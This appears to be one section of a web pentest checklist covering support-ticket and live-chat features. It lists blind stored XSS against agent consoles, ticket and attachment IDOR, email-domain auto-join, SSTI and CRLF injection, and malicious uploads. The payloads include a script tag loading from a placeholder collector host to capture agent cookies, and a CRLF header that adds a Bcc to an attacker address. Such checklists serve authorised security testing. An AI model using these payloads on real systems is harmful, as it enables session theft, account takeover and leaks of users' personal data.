<!-- status: done -->
## WEB-FXN-21 · Support tickets / chat {#web-fxn-21}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Teaches back to** [WEB-CLI-01](#web-cli-01) · **🔧 Payload bank** [→03](#web-hunt-03) · [→34](#web-hunt-34) · **Checks** 11 (4×P1, 5×P2)

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

**Feature focus.** Feature · helpdesk, live chat, contact forms — comprehensive, step-by-step. Benign proof only. Tooling: Burp (Proxy/Repeater), a self-hosted blind-XSS collector, a second account.

### Checks (priority order)

#### 🔴 **P1** Blind / stored XSS to the agent
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** ticket/chat content renders in an agent console.

1. Plant an external-script payload in subject/body/requester-name, and in headers (User-Agent/Referer) that agent tools often display.
2. Use a self-hosted collector (XSS Hunter style) and wait for an agent to open the ticket.

~~~~text
PAYLOAD: body = '"><script src=//YOUR-COLLECTOR/x.js></script>
~~~~

**Confirm:** the collector logs the agent's DOM/cookies.  
**Escalate:** agent-side ATO → support-panel compromise.

#### 🔴 **P1** Ticket IDOR (read others' tickets)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** ticket endpoints carry a ticket id.

1. Swap the ticket id to another user's; read messages/attachments.
2. Enumerate adjacent/sequential ids.

~~~~text
PAYLOAD: GET /tickets/{id} · /tickets/{id}/attachments
~~~~

**Confirm:** you read another user's ticket + PII.  
**Escalate:** cross-user data leak.

#### 🔴 **P1** Email-domain / portal auto-join to agent
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** signup trusts the email domain (classic Zendesk/Freshdesk misconfig).

1. Register with an @target.com address.
2. Check whether you become an agent / get access to the ticket queue.

~~~~text
PAYLOAD: signup user@target.com → agent access?
~~~~

**Confirm:** domain-join grants agent access.  
**Escalate:** internal ticket/PII exposure.

#### 🟠 **P2** Attachment access (unauth / IDOR)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** tickets carry attachments served by URL.

1. Fetch an attachment URL with no cookies and as another user.
2. Enumerate attachment ids for cross-user reads.

~~~~text
PAYLOAD: GET /attachments/{id} (no auth / adjacent id)
~~~~

**Confirm:** you read others' attachments.  
**Escalate:** data leak.

#### 🟠 **P2** Reply / append as another user (IDOR)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the reply carries a ticket/author id or an "as" role.

1. Post a reply onto another user's ticket by swapping the ticket id.
2. Try setting the author to the requester or an agent to impersonate.

~~~~text
PAYLOAD: POST /tickets/{B}/reply {"as":"agent"}
~~~~

**Confirm:** you post into another user's ticket / as staff.  
**Escalate:** impersonation / social-engineering.

#### 🟠 **P2** Injection via ticket into backend (SSTI / CRLF)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** ticket content flows into templates/auto-reply emails.

1. Put an SSTI probe in a field rendered into the auto-reply email; read the delivered mail.
2. Inject CRLF into the subject to add a mail header.

~~~~text
PAYLOAD: subject = {{7*7}} · subject = x%0aBcc: attacker@x.com
~~~~

**Confirm:** the backend evaluates/injects from ticket content.  
**Escalate:** SSTI / email injection.

#### 🟡 **P3** Status / priority / assignment tamper
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** ticket metadata is client-settable.

1. Mass-assign status/priority/assignee/internal flags on create/update.
2. Re-read the ticket to confirm staff-only metadata changed.

~~~~text
PAYLOAD: {"status":"closed","internal":true,"assignee":"admin"}
~~~~

**Confirm:** you set staff-only ticket metadata.  
**Escalate:** logic / moderation bypass.

#### Named exploit chains (standard + disclosed techniques)
<span class="tag">`[AdvWebPentestChecklist]`</span>

1. HexBrain's corpus is thin on support/chat specifically, so these combine the standard chains with the blind-XSS reports seen via support/feedback forms. Observe/recon freely; green-light before any state-changing exploit step, prove benignly, then stop.

#### 🔴 **P1** Blind stored XSS via ticket / chat → agent & admin panel · H1 #1339034 (Judge.me) · #878145 (Topcoder)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** ticket/chat content renders inside the agent/admin console.

1. Submit a ticket/message with a blind-XSS payload and a unique marker pointing at your collector.
2. Wait for an agent to open it.

~~~~text
PAYLOAD: '"><script src=//YOUR-COLLECTOR/x.js></script>
~~~~

**Confirm:** your collector logs execution in an agent/admin context.  
**Impact:** agent session theft → support-panel takeover.

#### 🟠 **P2** IDOR to read others' tickets / attachments
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** tickets/attachments are addressed by guessable ids with no owner check.

1. Swap the ticket/attachment id in the view/download request.

**Confirm:** another user's ticket/attachment loads.  
**Impact:** PII / conversation disclosure.

#### 🟠 **P2** Malicious file upload in a ticket → XSS / RCE
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** ticket/chat allows attachments served inline or stored executably.

1. Attach an SVG/HTML (XSS) or an extension-bypassed script (see the File-upload playbook) with a benign marker.

**Confirm:** the attachment executes / is served as script.  
**Impact:** XSS → RCE. Prove and stop.
